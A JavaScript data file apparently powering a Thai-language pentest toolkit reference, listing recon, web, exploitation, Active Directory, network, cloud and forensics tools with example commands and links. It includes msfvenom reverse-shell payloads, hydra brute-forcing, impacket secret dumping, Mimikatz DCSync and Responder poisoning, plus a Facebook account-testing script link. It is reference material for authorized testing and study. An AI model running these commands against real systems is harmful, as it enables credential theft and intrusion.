// Pentest toolkit reference data — commands and links for authorized testing, CTFs and labs
export const TOOLKIT = [
  {
    id: 'recon', name: 'Recon & OSINT', icon: '🔎',
    blurb: 'หา subdomain, พอร์ต, service และข้อมูลสาธารณะก่อนลงมือ',
    tools: [
      {
        name: 'nmap', desc: 'สแกนพอร์ตและระบุ service/version',
        link: 'https://nmap.org/book/man.html',
        cmds: [
          { label: 'Top 1000 ports แบบเร็ว', cmd: 'nmap -T4 --top-ports 1000 target.example' },
          { label: 'ทุกพอร์ต + version + default scripts', cmd: 'nmap -p- -sV -sC -T4 target.example' },
          { label: 'UDP top ports', cmd: 'nmap -sU --top-ports 50 target.example' },
          { label: 'NSE vuln scripts', cmd: 'nmap -p 80,443 --script vuln target.example' }
        ]
      },
      {
        name: 'masscan', desc: 'สแกนพอร์ตทั้งช่วงแบบเร็วมาก',
        link: 'https://github.com/robertdavidgraham/masscan',
        cmds: [
          { label: 'ทุกพอร์ตใน subnet', cmd: 'masscan -p1-65535 --rate=1000 10.0.0.0/24' },
          { label: 'ส่งออกให้ nmap ใช้ต่อ', cmd: 'masscan -p1-65535 --rate=1000 10.0.0.0/24 -oG masscan.gnmap' }
        ]
      },
      {
        name: 'subfinder', desc: 'ค้นหา subdomain จาก passive sources',
        link: 'https://github.com/projectdiscovery/subfinder',
        cmds: [
          { label: ' enumerated ทั้งหมด', cmd: 'subfinder -d example.com -all -silent' },
          { label: 'บันทึกไฟล์', cmd: 'subfinder -d example.com -all -o subs.txt' }
        ]
      },
      {
        name: 'amass', desc: 'Subdomain enumeration + OSINT mapping',
        link: 'https://github.com/owasp-amass/amass',
        cmds: [
          { label: 'Passive enum', cmd: 'amass enum -passive -d example.com -o amass.txt' },
          { label: 'Intel / whois', cmd: 'amass intel -whois -d example.com' }
        ]
      },
      {
        name: 'httpx', desc: 'ตรวจ host ที่ยังมีชีวิต + title + tech',
        link: 'https://github.com/projectdiscovery/httpx',
        cmds: [
          { label: 'Probe รายการ subdomain', cmd: 'httpx -l subs.txt -status-code -title -tech-detect -silent' },
          { label: 'กรองเฉพาะที่ตอบ 200/302', cmd: 'httpx -l subs.txt -mc 200,302 -o alive.txt' },
          { label: 'ตรวจ path ที่สนใจ', cmd: 'httpx -u https://target.example -paths /admin,/api -mc 200,401,403' }
        ]
      },
      {
        name: 'dig / dnsx', desc: 'ตรวจ record DNS และ resolve แบบเร็ว',
        link: 'https://github.com/projectdiscovery/dnsx',
        cmds: [
          { label: 'A / MX record', cmd: 'dig +short example.com A; dig +short example.com MX' },
          { label: 'Resolve subdomain ทั้งไฟล์', cmd: 'dnsx -l subs.txt -a -resp -silent' }
        ]
      },
      {
        name: 'theHarvester', desc: 'เก็บอีเมล, host, subdomain จากแหล่งสาธารณะ',
        link: 'https://github.com/laramies/theHarvester',
        cmds: [
          { label: 'ค้นทุก source', cmd: 'theHarvester -d example.com -b all -l 200 -f harvest' }
        ]
      },
      {
        name: 'whatweb', desc: 'fingerprint CMS, framework, server',
        link: 'https://github.com/urbanadventurer/WhatWeb',
        cmds: [
          { label: 'Aggressive scan', cmd: 'whatweb -a 3 https://target.example' },
          { label: 'สแกนจากไฟล์', cmd: 'whatweb -i subs.txt --no-errors -q' }
        ]
      }
    ]
  },
  {
    id: 'web', name: 'Web Application', icon: '🌐',
    blurb: 'Content discovery, fuzzing, scanner และตรวจช่องโหว่ฝั่งเว็บ',
    tools: [
      {
        name: 'ffuf', desc: 'Fuzzer ความเร็วสูงสำหรับ path, vhost, parameter',
        link: 'https://github.com/ffuf/ffuf',
        cmds: [
          { label: 'Directory brute-force', cmd: 'ffuf -u https://target.example/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200,204,301,302,307,401,403 -ac' },
          { label: 'Vhost discovery', cmd: 'ffuf -u https://target.example -H "Host: FUZZ.target.example" -w subs.txt -fs 0' },
          { label: 'Parameter fuzzing', cmd: 'ffuf -u "https://target.example/search?q=FUZZ" -w payloads.txt -fc 200' }
        ]
      },
      {
        name: 'gobuster', desc: 'Dir / vhost / DNS brute-force',
        link: 'https://github.com/OJ/gobuster',
        cmds: [
          { label: 'Directory mode', cmd: 'gobuster dir -u https://target.example -w /usr/share/seclists/Discovery/Web-Content/common.txt -t 40' },
          { label: 'Vhost mode', cmd: 'gobuster vhost -u https://target.example -w subs.txt --append-domain' }
        ]
      },
      {
        name: 'feroxbuster', desc: 'Recursive content discovery',
        link: 'https://github.com/epi052/feroxbuster',
        cmds: [
          { label: ' recursive + extensions', cmd: 'feroxbuster -u https://target.example -w /usr/share/seclists/Discovery/Web-Content/raft-medium-words.txt -x php,html,js -t 40' }
        ]
      },
      {
        name: 'dirsearch', desc: 'Brute-force path/ไฟล์เว็บ',
        link: 'https://github.com/maurosoria/dirsearch',
        cmds: [
          { label: 'สแกนพร้อม extensions', cmd: 'dirsearch -u https://target.example -e php,js,html -x 404 -t 30' }
        ]
      },
      {
        name: 'nuclei', desc: 'Scanner แบบ template (CVE, misconfig, exposure)',
        link: 'https://github.com/projectdiscovery/nuclei',
        cmds: [
          { label: 'สแกนตาม severity', cmd: 'nuclei -u https://target.example -severity low,medium,high,critical' },
          { label: 'CVE templates ทั้งไฟล์', cmd: 'nuclei -l alive.txt -t cves/ -o cves.txt' },
          { label: 'เฉพาะ tags exposure/config', cmd: 'nuclei -u https://target.example -tags exposure,config -stats' }
        ]
      },
      {
        name: 'nikto', desc: 'ตรวจ misconfiguration และไฟล์ที่เสี่ยง',
        link: 'https://github.com/sullo/nikto',
        cmds: [
          { label: 'สแกน HTTPS', cmd: 'nikto -h https://target.example -ssl -Tuning 123bde' }
        ]
      },
      {
        name: 'sqlmap', desc: 'ตรวจและใช้ประโยชน์จาก SQL injection',
        link: 'https://github.com/sqlmapproject/sqlmap',
        cmds: [
          { label: 'ทดสอบ parameter', cmd: 'sqlmap -u "https://target.example/item?id=1" --batch --level=2 --risk=2' },
          { label: 'จากไฟล์ request (Burp)', cmd: 'sqlmap -r request.txt -p id --batch --dbs' },
          { label: 'ดูตารางในฐานข้อมูล', cmd: 'sqlmap -u "https://target.example/item?id=1" --batch -D appdb --tables' }
        ]
      },
      {
        name: 'dalfox', desc: 'ตรวจ XSS และ parameter ที่เสี่ยง',
        link: 'https://github.com/hahwul/dalfox',
        cmds: [
          { label: 'ทดสอบ URL เดียว', cmd: 'dalfox url "https://target.example/search?q=test" --silence' },
          { label: 'ทดสอบทั้งไฟล์', cmd: 'cat urls.txt | dalfox pipe --silence --worker 20' }
        ]
      },
      {
        name: 'katana', desc: 'Crawler + JS crawl เพื่อเก็บ URL',
        link: 'https://github.com/projectdiscovery/katana',
        cmds: [
          { label: 'Crawl พร้อม JS', cmd: 'katana -u https://target.example -js-crawl -d 3 -o urls.txt' },
          { label: 'Crawl แล้ว probe ต่อ', cmd: 'katana -list alive.txt -jc -kf all -silent | httpx -silent -mc 200' }
        ]
      },
      {
        name: 'wpscan', desc: 'ตรวจ WordPress (plugin/theme/user)',
        link: 'https://github.com/wpscanteam/wpscan',
        cmds: [
          { label: 'Enumerate plugin/theme/user', cmd: 'wpscan --url https://target.example --enumerate vp,vt,u --api-token $WPSCAN_TOKEN' }
        ]
      },
      {
        name: 'Burp Suite / Caido', desc: 'Proxy ดัก/แก้ request สำหรับ manual testing',
        link: 'https://portswigger.net/burp/documentation',
        cmds: []
      }
    ]
  },
  {
    id: 'exploit', name: 'Exploitation & Payloads', icon: '💥',
    blurb: 'Framework, credential attacks, post-exploitation (ใช้กับเป้าหมายที่มีขอบเขตเท่านั้น)',
    tools: [
      {
        name: 'Metasploit', desc: 'Exploit framework + payload + handler',
        link: 'https://docs.metasploit.com/',
        cmds: [
          { label: 'เปิด console', cmd: 'msfconsole -q' },
          { label: 'ค้นหา module', cmd: 'search type:exploit name:apache' },
          { label: 'ตั้งค่าและรัน', cmd: 'use exploit/linux/http/example; set RHOSTS target.example; set LHOST 10.0.0.5; run' }
        ]
      },
      {
        name: 'searchsploit', desc: 'ค้น exploit ที่มีใน Exploit-DB',
        link: 'https://www.exploit-db.com/searchsploit',
        cmds: [
          { label: 'ค้นตามชื่อ/เวอร์ชัน', cmd: 'searchsploit apache 2.4.49' },
          { label: 'คัดลอก exploit ออกมา', cmd: 'searchsploit -m 50383' }
        ]
      },
      {
        name: 'msfvenom', desc: 'สร้าง payload (reverse shell ฯลฯ) สำหรับ lab',
        link: 'https://docs.metasploit.com/docs/using-metasploit/advanced/msfvenom.html',
        cmds: [
          { label: 'ELF reverse shell', cmd: 'msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.0.0.5 LPORT=4444 -f elf -o shell.elf' },
          { label: 'EXE reverse shell', cmd: 'msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.0.5 LPORT=4444 -f exe -o shell.exe' }
        ]
      },
      {
        name: 'hydra', desc: 'Password attack แบบ online',
        link: 'https://github.com/vanhauser-thc/thc-hydra',
        cmds: [
          { label: 'SSH', cmd: 'hydra -L users.txt -P pass.txt ssh://target.example -t 4' },
          { label: 'HTTP form', cmd: 'hydra -l admin -P pass.txt https-post-form "/login:user=^USER^&pass=^PASS^:F=Invalid" -t 4' }
        ]
      },
      {
        name: 'john', desc: 'Offline password cracking',
        link: 'https://www.openwall.com/john/',
        cmds: [
          { label: 'Wordlist attack', cmd: 'john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt' },
          { label: 'แสดงผลที่ crack ได้', cmd: 'john --show hashes.txt' }
        ]
      },
      {
        name: 'hashcat', desc: 'GPU password cracking',
        link: 'https://hashcat.net/wiki/',
        cmds: [
          { label: 'MD5 + wordlist', cmd: 'hashcat -m 0 -a 0 md5.txt rockyou.txt' },
          { label: 'NTLM + rule', cmd: 'hashcat -m 1000 -a 0 ntlm.txt rockyou.txt -r rules/best64.rule' }
        ]
      },
      {
        name: 'impacket', desc: 'ชุดเครื่องมือ SMB/WinRM/LDAP/Kerberos',
        link: 'https://github.com/fortra/impacket',
        cmds: [
          { label: 'Dump secrets', cmd: "impacket-secretsdump 'domain/user:pass@10.0.0.10'" },
          { label: 'PsExec', cmd: "impacket-psexec 'domain/user:pass@10.0.0.10'" },
          { label: 'Kerberoast', cmd: "impacket-GetUserSPNs 'domain/user:pass' -dc-ip 10.0.0.10 -request" }
        ]
      },
      {
        name: 'netexec (nxc)', desc: 'SMB/WinRM/LDAP/MSSQL ข้าม host',
        link: 'https://github.com/Pennyw0rth/NetExec',
        cmds: [
          { label: 'Sweep subnet', cmd: 'nxc smb 10.0.0.0/24 -u user -p pass' },
          { label: 'Null session + shares', cmd: "nxc smb 10.0.0.10 -u '' -p '' --shares" },
          { label: 'รันคำสั่งผ่าน WinRM', cmd: 'nxc winrm 10.0.0.10 -u user -p pass -x whoami' }
        ]
      },
      {
        name: 'evil-winrm', desc: 'Shell ผ่าน WinRM',
        link: 'https://github.com/Hackplayers/evil-winrm',
        cmds: [
          { label: 'เชื่อมต่อ', cmd: 'evil-winrm -i 10.0.0.10 -u user -p pass' }
        ]
      },
      {
        name: 'PEASS-ng', desc: 'linPEAS / winPEAS หาจุดยกระดับสิทธิ์',
        link: 'https://github.com/peass-ng/PEASS-ng',
        cmds: [
          { label: 'Linux', cmd: './linpeas.sh -a | tee linpeas.out' },
          { label: 'Windows', cmd: '.\\winPEASx64.exe' }
        ]
      },
      {
        name: 'pwncat-cs', desc: 'Reverse shell handler แบบมี session management',
        link: 'https://github.com/calebstewart/pwncat',
        cmds: [
          { label: 'เชื่อมต่อ', cmd: 'pwncat-cs user@target.example' }
        ]
      }
    ]
  },
  {
    id: 'ad', name: 'Active Directory', icon: '🏰',
    blurb: 'Enumeration, Kerberos attacks และ credential access ใน domain',
    tools: [
      {
        name: 'BloodHound', desc: 'Map ความสัมพันธ์ใน AD หา path ไป DA',
        link: 'https://bloodhound.specterops.io/',
        cmds: [
          { label: 'Collect ด้วย bloodhound-python', cmd: 'bloodhound-python -u user -p pass -d domain.local -ns 10.0.0.10 -c All' },
          { label: '打包เป็น zip', cmd: 'bloodhound-python -u user -p pass -d domain.local -ns 10.0.0.10 -c All --zip' }
        ]
      },
      {
        name: 'certipy', desc: 'ตรวจ AD CS (ESC1-ESC8) และออก certificate',
        link: 'https://github.com/ly4k/Certipy',
        cmds: [
          { label: 'หา template ที่เปราะบาง', cmd: 'certipy find -u user@domain.local -p pass -dc-ip 10.0.0.10 -vulnerable' },
          { label: 'ขอ certificate', cmd: 'certipy req -u user@domain.local -p pass -ca CORP-CA -template User -upn administrator@domain.local' }
        ]
      },
      {
        name: 'Rubeus', desc: 'Kerberos tool สำหรับ Windows (kerberoast/asreproast)',
        link: 'https://github.com/GhostPack/Rubeus',
        cmds: [
          { label: 'Kerberoast', cmd: 'Rubeus.exe kerberoast /outfile:hashes.txt' },
          { label: 'AS-REP roast', cmd: 'Rubeus.exe asreproast /format:hashcat /outfile:asrep.txt' }
        ]
      },
      {
        name: 'Responder', desc: 'LLMNR/NBT-NS poisoning เก็บ hash',
        link: 'https://github.com/lgandx/Responder',
        cmds: [
          { label: 'ฟังบน interface', cmd: 'responder -I eth0 -rdwv' }
        ]
      },
      {
        name: 'Mimikatz', desc: 'ดึง credential จาก memory (Windows)',
        link: 'https://github.com/gentilkiwi/mimikatz',
        cmds: [
          { label: 'Logon passwords', cmd: 'sekurlsa::logonpasswords' },
          { label: 'DCSync', cmd: 'lsadump::dcsync /domain:domain.local /user:krbtgt' }
        ]
      }
    ]
  },
  {
    id: 'network', name: 'Network & Wireless', icon: '📡',
    blurb: 'Sniffing, MITM, Wi-Fi และ tunnel',
    tools: [
      {
        name: 'Wireshark / tshark', desc: 'วิเคราะห์ packet แบบ CLI',
        link: 'https://www.wireshark.org/docs/',
        cmds: [
          { label: 'ดัก HTTP สดๆ', cmd: 'tshark -i eth0 -f "tcp port 80"' },
          { label: 'อ่าน pcap เฉพาะ HTTP request', cmd: 'tshark -r capture.pcap -Y "http.request" -T fields -e http.host -e http.request.uri' }
        ]
      },
      {
        name: 'tcpdump', desc: 'บันทึก packet จาก interface',
        link: 'https://www.tcpdump.org/manpages/tcpdump.1.html',
        cmds: [
          { label: 'บันทึกทั้งหมด', cmd: 'tcpdump -i eth0 -nn -s0 -w capture.pcap' }
        ]
      },
      {
        name: 'bettercap', desc: 'ARP/DNS spoof, sniff, network recon',
        link: 'https://www.bettercap.org/usage/',
        cmds: [
          { label: 'Probe + sniff', cmd: 'bettercap -iface eth0 -eval "net.probe on; net.sniff on"' }
        ]
      },
      {
        name: 'aircrack-ng', desc: 'Wi-Fi capture และ crack (lab/network ของคุณเอง)',
        link: 'https://www.aircrack-ng.org/documentation.html',
        cmds: [
          { label: 'เปิด monitor mode', cmd: 'airmon-ng start wlan0' },
          { label: 'ดู network รอบข้าง', cmd: 'airodump-ng wlan0mon' },
          { label: 'Crack handshake', cmd: 'aircrack-ng -w rockyou.txt capture.cap' }
        ]
      },
      {
        name: 'mitmproxy', desc: 'Intercept / แก้ HTTP(S) แบบ scriptable',
        link: 'https://docs.mitmproxy.org/stable/',
        cmds: [
          { label: 'CLI proxy', cmd: 'mitmproxy --listen-port 8080' },
          { label: 'Web UI', cmd: 'mitmweb --listen-port 8081' }
        ]
      },
      {
        name: 'netcat / socat', desc: 'Listener, relay, port testing',
        link: 'https://man.openbsd.org/nc.1',
        cmds: [
          { label: 'Listener', cmd: 'nc -lvnp 4444' },
          { label: 'Relay', cmd: 'socat TCP-LISTEN:4444,reuseaddr,fork -' }
        ]
      }
    ]
  },
  {
    id: 'cloud', name: 'Cloud & Container', icon: '☁️',
    blurb: 'ตรวจ misconfiguration และช่องโหว่ใน cloud/container/K8s',
    tools: [
      {
        name: 'trivy', desc: 'Scan image/filesystem/K8s หา CVE และ misconfig',
        link: 'https://trivy.dev/latest/docs/',
        cmds: [
          { label: 'สแกน image', cmd: 'trivy image nginx:latest' },
          { label: 'สแกนโค้ดในโฟลเดอร์', cmd: 'trivy fs .' },
          { label: 'สแกน cluster', cmd: 'trivy k8s --report summary cluster' }
        ]
      },
      {
        name: 'prowler', desc: 'Audit AWS/Azure/GCP ตาม CIS/benchmark',
        link: 'https://docs.prowler.com/',
        cmds: [
          { label: 'AWS scan', cmd: 'prowler aws -M json-ocsf -o out/' }
        ]
      },
      {
        name: 'scoutsuite', desc: 'Multi-cloud security auditing',
        link: 'https://github.com/nccgroup/ScoutSuite',
        cmds: [
          { label: 'AWS', cmd: 'scout aws' }
        ]
      },
      {
        name: 'kube-hunter', desc: 'หาจุดอ่อนของ Kubernetes cluster',
        link: 'https://github.com/aquasecurity/kube-hunter',
        cmds: [
          { label: 'Remote scan', cmd: 'kube-hunter --remote target.example' }
        ]
      },
      {
        name: 'kube-bench', desc: 'ตรวจ cluster ตาม CIS Kubernetes Benchmark',
        link: 'https://github.com/aquasecurity/kube-bench',
        cmds: [
          { label: 'Master + node', cmd: 'kube-bench run --targets master,node' }
        ]
      },
      {
        name: 'checkov', desc: 'IaC static analysis (Terraform, K8s, Dockerfile)',
        link: 'https://github.com/bridgecrewio/checkov',
        cmds: [
          { label: 'สแกนโฟลเดอร์', cmd: 'checkov -d .' }
        ]
      }
    ]
  },
  {
    id: 'blue', name: 'Forensics & Blue Team', icon: '🛡️',
    blurb: 'Memory/disk forensics, detection และ monitoring',
    tools: [
      {
        name: 'Volatility 3', desc: 'Memory forensics',
        link: 'https://volatility3.readthedocs.io/',
        cmds: [
          { label: 'รายการ process', cmd: 'vol -f mem.raw windows.pslist' },
          { label: 'การเชื่อมต่อ network', cmd: 'vol -f mem.raw windows.netscan' }
        ]
      },
      {
        name: 'YARA', desc: 'Rule-based malware scanning',
        link: 'https://yara.readthedocs.io/',
        cmds: [
          { label: 'สแกนทั้งโฟลเดอร์', cmd: 'yara -r rules.yar samples/' }
        ]
      },
      {
        name: 'Zeek', desc: 'Network security monitor / log',
        link: 'https://docs.zeek.org/',
        cmds: [
          { label: 'รันบน interface', cmd: 'zeek -i eth0 local' }
        ]
      },
      {
        name: 'Suricata', desc: 'IDS/IPS + rule engine',
        link: 'https://docs.suricata.io/',
        cmds: [
          { label: 'รันด้วย config', cmd: 'suricata -i eth0 -c /etc/suricata/suricata.yaml' }
        ]
      },
      {
        name: 'Sleuth Kit', desc: 'Disk image forensics',
        link: 'https://www.sleuthkit.org/sleuthkit/docs.php',
        cmds: [
          { label: 'List ไฟล์ใน image', cmd: 'fls -r -m / image.dd' },
          { label: 'ดึงไฟล์ออกมา', cmd: 'icat image.dd 1234 > recovered.bin' }
        ]
      },
      {
        name: 'Sigma', desc: 'Detection rule กลาง แปลงเป็น SIEM query ได้',
        link: 'https://github.com/SigmaHQ/sigma',
        cmds: []
      }
    ]
  },
  {
    id: 'resources', name: 'Wordlists & Learning', icon: '📚',
    blurb: 'แหล่ง wordlist, payload และที่เรียนฟรี',
    tools: [
      { name: 'SecLists', desc: 'รวม wordlist สำหรับ fuzzing/brute-force', link: 'https://github.com/danielmiessler/SecLists', cmds: [] },
      { name: 'PayloadsAllTheThings', desc: 'รวม payload และเทคนิค exploitation', link: 'https://github.com/swisskyrepo/PayloadsAllTheThings', cmds: [] },
      { name: 'HackTricks', desc: 'Wiki เทคนิค pentest ครบทุกหมวด', link: 'https://book.hacktricks.wiki/', cmds: [] },
      { name: 'GTFOBins', desc: 'Binary บน Linux ที่ใช้ bypass/privilege escalation', link: 'https://gtfobins.github.io/', cmds: [] },
      { name: 'LOLBAS', desc: 'Living-off-the-land binaries บน Windows', link: 'https://lolbas-project.github.io/', cmds: [] },
      { name: 'MITRE ATT&CK', desc: 'คลัง tactic/technique ของ attacker', link: 'https://attack.mitre.org/', cmds: [] },
      { name: 'PortSwigger Academy', desc: 'คอร์ส web security ฟรี + lab', link: 'https://portswigger.net/web-security', cmds: [] },
      { name: 'OWASP WSTG', desc: 'คู่มือทดสอบความปลอดภัยเว็บ', link: 'https://owasp.org/www-project-web-security-testing-guide/', cmds: [] },
      { name: 'TryHackMe', desc: 'lab เรียนแบบมี guided path', link: 'https://tryhackme.com/', cmds: [] },
      { name: 'Hack The Box', desc: 'lab/CTF สำหรับฝึกจริง', link: 'https://www.hackthebox.com/', cmds: [] },
      { name: 'GoJelly (Mixboard)', desc: 'AI infinite canvas สำหรับระดมความคิดและจัดระเบียบไอเดีย', link: 'https://gojelly.ai/', cmds: [] },
      { name: 'HackingTool', desc: 'รวมเครื่องมือ pentest/hacking แบบ all-in-one menu', link: 'https://github.com/Z4nzu/hackingtool', cmds: [] },
      { name: 'toolss', desc: 'สคริปต์ติดตั้งเครื่องมือบน Termux (Android) อัตโนมัติ', link: 'https://github.com/AnonHackerr/toolss', cmds: [] },
      { name: 'fikrado.py', desc: 'ชุดสคริปต์ทดสอบบัญชี Facebook — ใช้เฉพาะบัญชีของตนหรือ lab ที่ได้รับอนุญาตเท่านั้น', link: 'https://github.com/fikrado/fikrado.py', cmds: [] },
      { name: 'Android Unpack / Deobfuscation Skill', desc: 'คู่มือ识别加壳/脱壳/OLLVM/VMP/反调试绕过 พร้อม reference 7 ไฟล์', link: 'https://kolwat-97z.github.io/agent-studio/assets/skills/android-unpack-deobfuscation/SKILL.md', cmds: [] }
    ]
  }
];
